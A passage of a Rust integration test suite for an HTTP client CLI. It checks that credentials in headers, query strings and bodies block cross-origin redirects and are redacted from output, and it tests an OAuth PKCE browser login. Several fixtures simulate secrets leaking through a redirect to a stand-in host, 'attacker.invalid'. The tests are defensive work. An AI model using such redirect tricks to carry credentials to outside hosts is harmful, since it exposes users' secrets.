            "<login><password>LiteralXmlUnclosedElement91",
            "unclosed-element",
        ),
        (
            "<login><password><![CDATA[LiteralXmlUnclosedCdata91",
            "unclosed-cdata",
        ),
        (
            "<login><password><!-- LiteralXmlUnclosedComment91",
            "unclosed-comment",
        ),
        (
            "<login><password value=\"LiteralXmlUnclosedAttr91\"",
            "unclosed-attribute",
        ),
        (
            "<login><password><password></password>LiteralAfter91</password></login>",
            "nested-same-name",
        ),
    ];
    for (body, name) in bodies {
        let file = format!("xml-{name}.http");
        dir.write(
            &file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: application/xml\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi(dir.path(), &["run", &file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{name}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{name}: {error}");
        assert!(
            error.contains(&format!("127.0.0.1:{}", target.addr.port())),
            "{name}: {error}"
        );
    }
    assert_eq!(source.request_count(), 11);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn raw_multipart_password_part_blocks_cross_origin_redirect() {
    let dir = TestDir::new("multipart-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "multipart.http",
        &format!(
            "\
POST {}/redirect-to-port-307?port={}
Content-Type: multipart/form-data; boundary=boundary

--boundary
Content-Disposition: form-data; name=\"password\"

LiteralMultipartSecret91
--boundary--
",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "multipart.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn malformed_multipart_credentials_block_cross_origin_307_redirect() {
    let source = TestServer::start();
    let target = TestServer::start();
    let cases = [
        (
            "no-boundary.http",
            "Content-Type: multipart/form-data",
            "Content-Disposition: form-data; name=\"password\"\n\nLiteralMultipartNoBoundary91",
            "LiteralMultipartNoBoundary91",
        ),
        (
            "no-markers.http",
            "Content-Type: multipart/form-data; boundary=b",
            "Content-Disposition: form-data; name=\"password\"\n\nLiteralMultipartNoMarkers91",
            "LiteralMultipartNoMarkers91",
        ),
        (
            "no-blank.http",
            "Content-Type: multipart/form-data; boundary=b",
            "--b\nContent-Disposition: form-data; name=\"password\"\nLiteralMultipartNoBlank91\n--b--",
            "LiteralMultipartNoBlank91",
        ),
    ];
    for (file, content_type, body, secret) in cases {
        let dir = TestDir::new("malformed-multipart-redirect");
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\n{content_type}\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{file}: {error}");
        assert!(
            error.contains(&format!("127.0.0.1:{}", target.addr.port())),
            "{file}: {error}"
        );
        assert!(!stdout(&out).contains(secret), "{file}: {}", stdout(&out));
        assert!(!stderr(&out).contains(secret), "{file}: {}", stderr(&out));
    }
    assert_eq!(source.request_count(), 3);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn short_url_password_body_blocks_cross_origin_307_redirect() {
    let source = TestServer::start();
    let target = TestServer::start();
    let cases = [
        (
            "plain.http",
            "Content-Type: text/plain",
            "callback https://user:AbC@example.test/x",
        ),
        (
            "json.http",
            "Content-Type: application/json",
            "{\"callback\":\"https://user:AbC@example.test/x\"}",
        ),
    ];
    for (file, content_type, body) in cases {
        let dir = TestDir::new("url-password-redirect");
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\n{content_type}\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{file}: {error}");
        assert!(
            error.contains(&format!("127.0.0.1:{}", target.addr.port())),
            "{file}: {error}"
        );
        assert!(!stdout(&out).contains("AbC"), "{file}: {}", stdout(&out));
        assert!(!stderr(&out).contains("AbC"), "{file}: {}", stderr(&out));
    }
    assert_eq!(source.request_count(), 2);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn apostrophe_prefix_numeric_array_blocks_cross_origin_307_redirect() {
    let source = TestServer::start();
    let target = TestServer::start();
    let cases = [
        (
            "array.http",
            "Here's the payload: {\"password\": [987654321]}",
        ),
        (
            "nested.http",
            "Here's the payload: {\"password\": {\"codes\": [987654321]}}",
        ),
    ];
    for (file, body) in cases {
        let dir = TestDir::new("apostrophe-array-redirect");
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{file}: {error}");
        assert!(
            error.contains(&format!("127.0.0.1:{}", target.addr.port())),
            "{file}: {error}"
        );
        assert!(
            !stdout(&out).contains("987654321"),
            "{file}: {}",
            stdout(&out)
        );
        assert!(
            !stderr(&out).contains("987654321"),
            "{file}: {}",
            stderr(&out)
        );
    }
    assert_eq!(source.request_count(), 2);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn short_capture_embedded_in_blocked_redirect_origin_is_redacted() {
    let dir = TestDir::new("capture-short-origin-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "capture.http",
        &format!(
            "\
# @name capture
# @capture id = jsonpath $.id
GET {base}/capture-abcd

###
GET {base}/go/{{{{id}}}}
"
        ),
    );
    let out = suzi(dir.path(), &["run", "capture.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    assert_eq!(results[0]["status"], 200, "{doc}");
    let error = results[1]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(
        error.contains("http://x***.attacker.invalid:9999"),
        "{error}"
    );
    assert!(!error.contains("xabcd"), "{error}");
    assert!(!error.contains("AbCd"), "{error}");
    assert_eq!(server.request_count(), 2);
}

#[test]
fn short_mixed_case_capture_does_not_corrupt_error_prose() {
    let dir = TestDir::new("short-capture-error-prose");
    let server = TestServer::start();
    dir.write(
        "capture-prose.http",
        &format!(
            "\
# @name capture
# @capture id = jsonpath $.id
# @assert status == 200
GET {}/capture-short

###
# @name blocked
GET {}/redirect-external-short/302
X-Api-Key: OtherSecret-91

###
# @name transport
GET http://127.0.0.1:9/
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "capture-prose.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let blocked = doc["results"][1]["error"].as_str().unwrap_or("");
    assert!(
        blocked.contains("blocked redirect to `http://abc.attacker.invalid:9999`"),
        "{blocked}"
    );
    assert!(blocked.contains("to the trusted origin"), "{blocked}");
    assert!(!blocked.contains("*** the trusted origin"), "{blocked}");
    let transport = doc["results"][2]["error"].as_str().unwrap_or("");
    assert!(transport.contains("failed"), "{transport}");
    assert!(!transport.contains("f***iled"), "{transport}");
}

#[test]
fn x_prefixed_sensitive_credentials_block_cross_origin_redirect() {
    let dir = TestDir::new("x-prefixed-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    let port = target.addr.port();
    dir.write(
        "x-prefixed.http",
        &format!(
            "\
# @name header
GET {}/redirect-to-port-307?port={port}
X-Access-Key: LiteralXAccessSecret91

###
# @name query
GET {}/redirect-to-port-307?x-access-key=LiteralXAccessSecret91&port={port}

###
# @name body
POST {}/redirect-to-port-307?port={port}
Content-Type: application/json

{{\"x-access-key\":\"LiteralXAccessSecret91\"}}
",
            source.base(),
            source.base(),
            source.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "x-prefixed.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 3, "{doc}");
    for result in results {
        assert_eq!(result["status"], 307, "{result}");
        let error = result["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{result}");
        assert!(error.contains(&format!("127.0.0.1:{port}")), "{result}");
    }
    assert_eq!(source.request_count(), 3);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn short_literal_credentials_do_not_corrupt_unrelated_errors() {
    let dir = TestDir::new("short-literal-error-prose");
    let server = TestServer::start();
    dir.write(
        "short-errors.http",
        &format!(
            "\
# @name blocked
GET {}/redirect-external-short/302?token=a

###
# @name transport
GET http://127.0.0.1:9/?token=a
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "short-errors.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let blocked = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(
        blocked.contains("blocked redirect to `http://"),
        "{blocked}"
    );
    assert!(blocked.contains("***"), "{blocked}");
    assert!(!blocked.contains("abc.attacker.invalid"), "{blocked}");
    assert!(
        blocked.contains("because this request carries"),
        "{blocked}"
    );
    let transport = doc["results"][1]["error"].as_str().unwrap_or("");
    assert!(transport.contains("failed"), "{transport}");
    assert!(!transport.contains("f***iled"), "{transport}");
}

#[test]
fn oauth_transport_error_redacts_short_literal_token_url_credentials() {
    let dir = TestDir::new("oauth-short-transport-redaction");
    dir.write(
        "oauth-short.http",
        "# @oauth client_credentials http://127.0.0.1:9/token?token=AbC client_id=id client_secret=secret123456\nGET http://127.0.0.1:9/me\n",
    );
    let out = suzi(dir.path(), &["run", "oauth-short.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("OAuth token request failed"), "{doc}");
    assert!(!error.contains("AbC"), "{error}");
    assert!(!stdout(&out).contains("AbC"), "{}", stdout(&out));
    assert!(!stderr(&out).contains("AbC"), "{}", stderr(&out));
}

#[test]
fn oauth_failure_redacts_target_short_literal_credentials_from_blocked_origin() {
    let dir = TestDir::new("oauth-failure-target-short-literal");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "oauth-failure.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/redirect-short-origin client_id=id client_secret=client-secret\nGET {base}/me?session_id=AbC\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "oauth-failure.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(
        error.contains("http://***.attacker.invalid:9999"),
        "{error}"
    );
    assert!(!error.contains("http://abc.attacker.invalid"), "{error}");
    assert!(
        !stdout(&out).contains("abc.attacker.invalid"),
        "{}",
        stdout(&out)
    );
    assert_eq!(server.request_count(), 1);
}

#[test]
fn form_field_sensitive_values_with_delimiters_block_and_redact() {
    let cases = [
        (
            "suffix.http",
            "# @form-field password=;SecretSuffix91\nPOST {base}/redirect-external-lowersuffix/302\n",
            "SecretSuffix91",
            "secretsuffix91",
            "http://***.attacker.invalid:9999",
        ),
        (
            "def.http",
            "# @form-field password=abc&def\nPOST {base}/redirect-external-lowerdef/302\n",
            "def.attacker.invalid",
            "def.attacker.invalid",
            "http://***.attacker.invalid:9999",
        ),
    ];
    for (file, source, raw, lower, expected_origin) in cases {
        let dir = TestDir::new("form-field-delimiter-redaction");
        let server = TestServer::start();
        let base = server.base();
        dir.write(file, &source.replace("{base}", &base));
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{file}: {doc}");
        assert!(error.contains(expected_origin), "{file}: {error}");
        for needle in [raw, lower] {
            assert!(!error.contains(needle), "{file}: {error}");
            assert!(!stdout(&out).contains(needle), "{file}: {}", stdout(&out));
            assert!(!stderr(&out).contains(needle), "{file}: {}", stderr(&out));
        }
        assert_eq!(server.request_count(), 1, "{file}");
    }
}

#[test]
fn short_literal_embedded_in_long_host_label_is_redacted() {
    let dir = TestDir::new("embedded-short-literal-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "embedded.http",
        &format!("GET {base}/redirect-external-embeddedabc/302\nX-Api-Key: AbC\n"),
    );
    let out = suzi(dir.path(), &["run", "embedded.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(
        error.contains("http://x***.attacker.invalid:9999"),
        "{error}"
    );
    assert!(!error.contains("xabc.attacker.invalid"), "{error}");
    assert_eq!(server.request_count(), 1);
}

#[test]
fn invalid_or_duplicate_redirect_directives_exit_2_before_http() {
    let dir = TestDir::new("redirects-invalid");
    let server = TestServer::start();
    let base = server.base();
    let cases = [
        ("# @redirects 101\n", 1, "malformed @redirects"),
        ("# @redirects -1\n", 1, "malformed @redirects"),
        ("# @redirects 1.5\n", 1, "malformed @redirects"),
        ("# @redirects\n", 1, "malformed @redirects"),
        ("# @redirects nope\n", 1, "malformed @redirects"),
        (
            "# @redirects 1\n# @redirects 2\n",
            2,
            "duplicate @redirects",
        ),
    ];
    for (directives, line, needle) in cases {
        dir.write(
            "bad.http",
            &format!("{directives}# @assert status == 200\nGET {base}/secure\n"),
        );
        let out = suzi(dir.path(), &["run", "bad.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "directives {directives:?}: stdout {}, stderr {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "directives {directives:?}");
        let err = stderr(&out);
        assert!(
            err.contains(&format!("bad.http:{line}:")),
            "{directives:?}: {err}"
        );
        assert!(err.contains(needle), "{directives:?}: {err}");
        assert_eq!(server.request_count(), 0, "directives {directives:?}");
    }
}

struct OAuthProcess {
    child: std::process::Child,
    stdout: Option<std::process::ChildStdout>,
    stderr_lines: mpsc::Receiver<String>,
    stderr_all: Arc<Mutex<String>>,
    stderr_handle: Option<JoinHandle<()>>,
    finished: bool,
}

impl OAuthProcess {
    fn start(dir: &Path, args: &[&str], envs: &[(&str, &str)]) -> Self {
        let mut cmd = suzi_bin();
        cmd.current_dir(dir)
            .args(args)
            .env_remove("SUZI_SECRET_API_TOKEN")
            .env_remove("SUZI_SECRET_DRY_TOK")
            .env_remove("BASE_URL")
            .env_remove("SUZI_IT_ENV_PLAIN")
            .env_remove("SUZI_IT_ENV_PREC");
        for key in [
            "HTTP_PROXY",
            "http_proxy",
            "HTTPS_PROXY",
            "https_proxy",
            "NO_PROXY",
            "no_proxy",
            "ALL_PROXY",
            "all_proxy",
        ] {
            cmd.env_remove(key);
        }
        for (key, value) in envs {
            cmd.env(key, value);
        }
        cmd.stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        let mut child = cmd.spawn().unwrap();
        let stdout = child.stdout.take();
        let stderr = child.stderr.take().unwrap();
        let stderr_all = Arc::new(Mutex::new(String::new()));
        let collected = Arc::clone(&stderr_all);
        let (line_tx, stderr_lines) = mpsc::channel();
        let stderr_handle = thread::spawn(move || {
            let mut reader = BufReader::new(stderr);
            loop {
                let mut line = String::new();
                match reader.read_line(&mut line) {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {
                        collected.lock().unwrap().push_str(&line);
                        let _ = line_tx.send(line);
                    }
                }
            }
        });
        Self {
            child,
            stdout,
            stderr_lines,
            stderr_all,
            stderr_handle: Some(stderr_handle),
            finished: false,
        }
    }

    fn read_authorize_url(&self) -> String {
        let deadline = Instant::now() + Duration::from_secs(10);
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            match self.stderr_lines.recv_timeout(remaining) {
                Ok(line) => {
                    let trimmed = line.trim_end_matches(['\r', '\n']);
                    if trimmed.starts_with("http://") || trimmed.starts_with("https://") {
                        return trimmed.to_string();
                    }
                }
                Err(_) => panic!(
                    "suzi did not print an OAuth authorization URL; stderr: {}",
                    self.stderr_all.lock().unwrap()
                ),
            }
        }
    }

    fn is_running(&mut self) -> bool {
        self.child.try_wait().unwrap().is_none()
    }

    fn finish(mut self) -> (Option<i32>, String, String) {
        let stdout_handle = self.stdout.take().map(|mut stdout| {
            thread::spawn(move || {
                let mut buf = Vec::new();
                let _ = stdout.read_to_end(&mut buf);
                buf
            })
        });
        let deadline = Instant::now() + Duration::from_secs(15);
        let status = loop {
            match self.child.try_wait().unwrap() {
                Some(status) => break status,
                None => {
                    if Instant::now() >= deadline {
                        let _ = self.child.kill();
                        let _ = self.child.wait();
                        self.finished = true;
                        panic!(
                            "suzi did not exit; stderr: {}",
                            self.stderr_all.lock().unwrap()
                        );
                    }
                    thread::sleep(Duration::from_millis(10));
                }
            }
        };
        self.finished = true;
        let stdout_bytes = stdout_handle
            .map(|handle| handle.join().unwrap())
            .unwrap_or_default();
        if let Some(handle) = self.stderr_handle.take() {
            let _ = handle.join();
        }
        let stderr_text = self.stderr_all.lock().unwrap().clone();
        (
            status.code(),
            String::from_utf8_lossy(&stdout_bytes).to_string(),
            stderr_text,
        )
    }
}

impl Drop for OAuthProcess {
    fn drop(&mut self) {
        if !self.finished {
            let _ = self.child.kill();
            let _ = self.child.wait();
        }
    }
}

struct AuthorizeInspect {
    params: BTreeMap<String, String>,
    redirect_uri: String,
    callback_addr: String,
}

fn inspect_authorize_url(url: &str) -> AuthorizeInspect {
    let query = url
        .split_once('?')
        .map(|(_, rest)| rest.split('#').next().unwrap_or(""))
        .unwrap_or("");
    let mut params = BTreeMap::new();
    for pair in query.split('&').filter(|pair| !pair.is_empty()) {
        let (key, value) = pair.split_once('=').unwrap_or((pair, ""));
        let key = percent_decode(key);
        let value = percent_decode(value);
        assert!(
            params.insert(key.clone(), value).is_none(),
            "duplicate authorize parameter `{key}` in {url}"
        );
    }
    let redirect_uri = params
        .get("redirect_uri")
        .cloned()
        .unwrap_or_else(|| panic!("missing redirect_uri in {url}"));
    let rest = redirect_uri
        .strip_prefix("http://127.0.0.1:")
        .unwrap_or_else(|| panic!("unexpected redirect_uri: {redirect_uri}"));
    let (port, path) = rest.split_once('/').expect("redirect_uri path");
    assert_eq!(path, "callback");
    assert_ne!(port, "0");
    let _: u16 = port.parse().unwrap();
    let callback_addr = format!("127.0.0.1:{port}");
    AuthorizeInspect {
        params,
        redirect_uri,
        callback_addr,
    }
}

fn callback_request(addr: &str, target: &str) -> (u16, BTreeMap<String, String>, String) {
    http_call(
        addr,
        &format!("GET {target} HTTP/1.1\r\nHost: {addr}\r\nConnection: close\r\n\r\n"),
    )
}

fn assert_listener_closed(addr: &str, label: &str) {
    let parsed: SocketAddr = addr.parse().unwrap();
    assert!(
        TcpStream::connect_timeout(&parsed, Duration::from_millis(200)).is_err(),
        "{label}: callback listener is still accepting connections"
    );
}

#[test]
fn oauth_browser_pkce_login_success_exchanges_code_and_redacts() {
    let dir = TestDir::new("oauth-browser-ok");
    let server = TestServer::start();
    let base = server.base();
    let client_secret = "browser-client-secret-3f9a";
    let access_token = "oauth-browser-access-token-8a7b";
    let refresh_token = "oauth-browser-refresh-token-9a8b";
    let code = "browser-auth-code-5c2d";
    dir.write(
        "login.http",
        &format!(
            "\
@base = {base}
@auth_base = {base}
@client = browser-client-id
# @name browser-login
# @assert status == 200
# @oauth browser {{{{base}}}}/oauth/browser/token authorize_url={{{{auth_base}}}}/authorize?existing=1&x=a%20b&leak={{{{secret:browser_secret}}}} client_id={{{{client}}}} client_secret={{{{secret:browser_secret}}}} scope=openid
GET {{{{base}}}}/oauth/browser/protected
"
        ),
    );
    let proc = OAuthProcess::start(
        dir.path(),
        &[
            "run",
            "login.http",
            "--no-browser",
            "--json",
            "--junit",
            "report.xml",
        ],
        &[("SUZI_SECRET_BROWSER_SECRET", client_secret)],
    );
    let authorize_url = proc.read_authorize_url();
    assert!(
        authorize_url.starts_with(&format!("{base}/authorize?")),
        "{authorize_url}"
    );
    assert!(!authorize_url.contains(client_secret), "{authorize_url}");
    assert!(authorize_url.contains("leak=***"), "{authorize_url}");
    let authorize = inspect_authorize_url(&authorize_url);
    assert_eq!(
        authorize.params.get("existing").map(String::as_str),
        Some("1")
    );
    assert_eq!(authorize.params.get("x").map(String::as_str), Some("a b"));
    assert_eq!(
        authorize.params.get("leak").map(String::as_str),
        Some("***")
    );
    assert_eq!(
        authorize.params.get("response_type").map(String::as_str),
        Some("code")
    );
    assert_eq!(
        authorize.params.get("client_id").map(String::as_str),
        Some("browser-client-id")
    );
    assert_eq!(
        authorize
            .params
            .get("code_challenge_method")
            .map(String::as_str),
        Some("S256")
    );
    assert_eq!(
        authorize.params.get("scope").map(String::as_str),
        Some("openid")
    );
    let state = authorize.params.get("state").cloned().expect("state");
    let challenge = authorize
        .params
        .get("code_challenge")
        .cloned()
        .expect("code_challenge");
    assert!(state.len() >= 22, "state too short: {state}");
    assert!(
        state
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_'),
        "{state}"
    );
    assert_eq!(challenge.len(), 43, "{challenge}");

    let (status, headers, body) = callback_request(
        &authorize.callback_addr,
        &format!("/callback?code={code}&state={state}"),
    );
    assert_eq!(status, 200, "{body}");
    assert_eq!(
        headers.get("content-type").map(String::as_str),
        Some("text/plain; charset=utf-8")
    );
    assert!(body.contains("complete"), "{body}");
    assert!(
        !body.contains("http://") && !body.contains("https://"),
        "callback page must not reference external resources: {body}"
    );
    assert!(
        !body.contains(code) && !body.contains(&state) && !body.contains(client_secret),
        "{body}"
    );

    let (exit, out, err) = proc.finish();
    assert_eq!(exit, Some(0), "stdout: {out}\nstderr: {err}");
    assert_eq!(
        err.lines().collect::<Vec<_>>(),
        vec![authorize_url.as_str()],
        "stderr should contain only the authorization URL: {err:?}"
    );
    let requests = server.requests();
    let token_requests: Vec<_> = requests
        .iter()
        .filter(|request| request.target == "/oauth/browser/token")
        .collect();
    assert_eq!(token_requests.len(), 1, "{requests:?}");
    let form = form_pairs(&token_requests[0].body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("authorization_code")
    );
    assert_eq!(
        form.get("client_id").map(String::as_str),
        Some("browser-client-id")
    );
    assert_eq!(form.get("code").map(String::as_str), Some(code));
    assert_eq!(
        form.get("redirect_uri").map(String::as_str),
        Some(authorize.redirect_uri.as_str())
    );
    assert_eq!(
        form.get("client_secret").map(String::as_str),
        Some(client_secret)
    );
    assert_eq!(form.get("scope").map(String::as_str), Some("openid"));
    let verifier = form.get("code_verifier").cloned().expect("code_verifier");
    assert_eq!(verifier.len(), 43, "{verifier}");
    assert!(
        verifier
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_'),
        "{verifier}"
    );
    let computed = URL_SAFE_NO_PAD.encode(Sha256::digest(verifier.as_bytes()));
    assert_eq!(computed, challenge, "PKCE S256 mismatch");

    let target_requests: Vec<_> = requests
        .iter()
        .filter(|request| request.target == "/oauth/browser/protected")
        .collect();
    assert_eq!(target_requests.len(), 1, "{requests:?}");
    let expected_auth = format!("Bearer {access_token}");
    assert_eq!(
        target_requests[0]
            .headers
            .get("authorization")
            .map(String::as_str),
        Some(expected_auth.as_str())
    );

    let doc: Value = serde_json::from_str(&out)
        .unwrap_or_else(|err| panic!("stdout was not JSON ({err}): {out:?}, stderr: {err:?}"));
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200);
    assert_eq!(result["response"]["headers"]["x-oauth-seen"], "Bearer ***");
    let response_body = result["response"]["body"].as_str().unwrap();
    assert!(
        response_body.contains("\"seen\":\"Bearer ***\""),
        "{response_body}"
    );
    assert!(
        response_body.contains("\"refresh\":\"***\""),
        "{response_body}"
    );

    let junit = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    let rest_err = err.replace(&authorize_url, "");
    for forbidden in [
        client_secret,
        access_token,
        refresh_token,
        code,
        verifier.as_str(),
        state.as_str(),
    ] {
        assert!(!out.contains(forbidden), "stdout leaked sensitive data");
        assert!(
            !rest_err.contains(forbidden),
            "stderr leaked sensitive data"
        );
        assert!(!junit.contains(forbidden), "junit leaked sensitive data");
    }
    assert_listener_closed(&authorize.callback_addr, "success");
}

#[test]
fn oauth_browser_callback_failures_fail_without_sending_target() {
    let cases: [(&str, &str, &str); 5] = [
        (
            "error",
            "error=access_denied&error_description=user%20denied%20login&state={state}",
            "access_denied",
        ),
        (
            "wrong-state",
            "code=callback-code&state=wrong-state-value",
            "state mismatch",
        ),
        ("missing-code", "state={state}", "missing `code`"),
        ("missing-state", "code=callback-code", "missing `state`"),
        (
            "duplicate-code",
            "code=one&code=two&state={state}",
            "duplicate",
        ),
    ];
    for (label, template, needle) in cases {
        let dir = TestDir::new(&format!("oauth-browser-fail-{label}"));
        let server = TestServer::start();
        let base = server.base();
        let client_secret = "browser-fail-secret-7d1e";
        dir.write(
            "login.http",
            &format!(
                "\
@base = {base}
# @name browser-login
# @oauth browser {{{{base}}}}/oauth/browser/token authorize_url={{{{base}}}}/authorize?x=1 client_id=c client_secret={{{{secret:browser_fail_secret}}}}
GET {{{{base}}}}/oauth/browser/protected
"
            ),
        );
        let proc = OAuthProcess::start(
            dir.path(),
            &["run", "login.http", "--no-browser", "--json"],
            &[("SUZI_SECRET_BROWSER_FAIL_SECRET", client_secret)],
        );
        let authorize_url = proc.read_authorize_url();
        let authorize = inspect_authorize_url(&authorize_url);
        let state = authorize.params.get("state").cloned().unwrap();
        let query = template.replace("{state}", &state);
        let (status, headers, body) =
            callback_request(&authorize.callback_addr, &format!("/callback?{query}"));
        assert_eq!(status, 400, "{label}: {body}");
        assert_eq!(
            headers.get("content-type").map(String::as_str),
            Some("text/plain; charset=utf-8"),
            "{label}"
        );
        assert!(body.contains("failed"), "{label}: {body}");
        assert!(
            !body.contains("http://")
                && !body.contains("https://")
                && !body.contains(&state)
                && !body.contains("callback-code")
                && !body.contains(client_secret),
            "{label}: {body}"
        );

        let (exit, out, err) = proc.finish();
        assert_eq!(exit, Some(1), "{label}: stdout {out}\nstderr {err}");
        assert_eq!(
            server.request_count(),
            0,
            "{label}: {:?}",
            server.requests()
        );
        assert!(out.contains(needle), "{label}: {out}");
        assert!(!out.contains("callback-code"), "{label}: {out}");
        assert!(!out.contains(client_secret), "{label}: {out}");
        let doc: Value = serde_json::from_str(&out).unwrap();
        assert_eq!(doc["results"][0]["status"], Value::Null, "{label}");
        assert!(doc["results"][0].get("response").is_none(), "{label}");
        let rest_err = err.replace(&authorize_url, "");
        assert!(!rest_err.contains(&state), "{label}: {rest_err}");
        assert!(!rest_err.contains(client_secret), "{label}: {rest_err}");
        assert_listener_closed(&authorize.callback_addr, label);
    }
}

#[test]
fn oauth_browser_callback_timeout_and_non_callback_requests() {
    let dir = TestDir::new("oauth-browser-timeout");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "login.http",
        &format!(
            "\
@base = {base}
# @name browser-login
# @oauth browser {{{{base}}}}/oauth/browser/token authorize_url={{{{base}}}}/authorize?x=1 client_id=c
GET {{{{base}}}}/oauth/browser/protected
"
        ),
    );
    let started = Instant::now();
    let mut proc = OAuthProcess::start(
        dir.path(),
        &[
            "run",
            "login.http",
            "--no-browser",
            "--json",
            "--oauth-login-timeout",
            "1",
        ],
        &[],
    );
    let authorize_url = proc.read_authorize_url();
    let authorize = inspect_authorize_url(&authorize_url);
    let state = authorize.params.get("state").cloned().unwrap();

    let (status, headers, body) = callback_request(&authorize.callback_addr, "/not-callback");
    assert_eq!(status, 404, "{body}");
    assert_eq!(
        headers.get("content-type").map(String::as_str),
        Some("text/plain; charset=utf-8")
    );
    assert!(
        proc.is_running(),
        "404 callback should not stop the listener"
    );
    let (status, _headers, body) = http_call(
        &authorize.callback_addr,
        &format!(
            "POST /callback?code=x&state={state} HTTP/1.1\r\nHost: {}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
            authorize.callback_addr
        ),
    );
    assert_eq!(status, 405, "{body}");
    assert!(
        proc.is_running(),
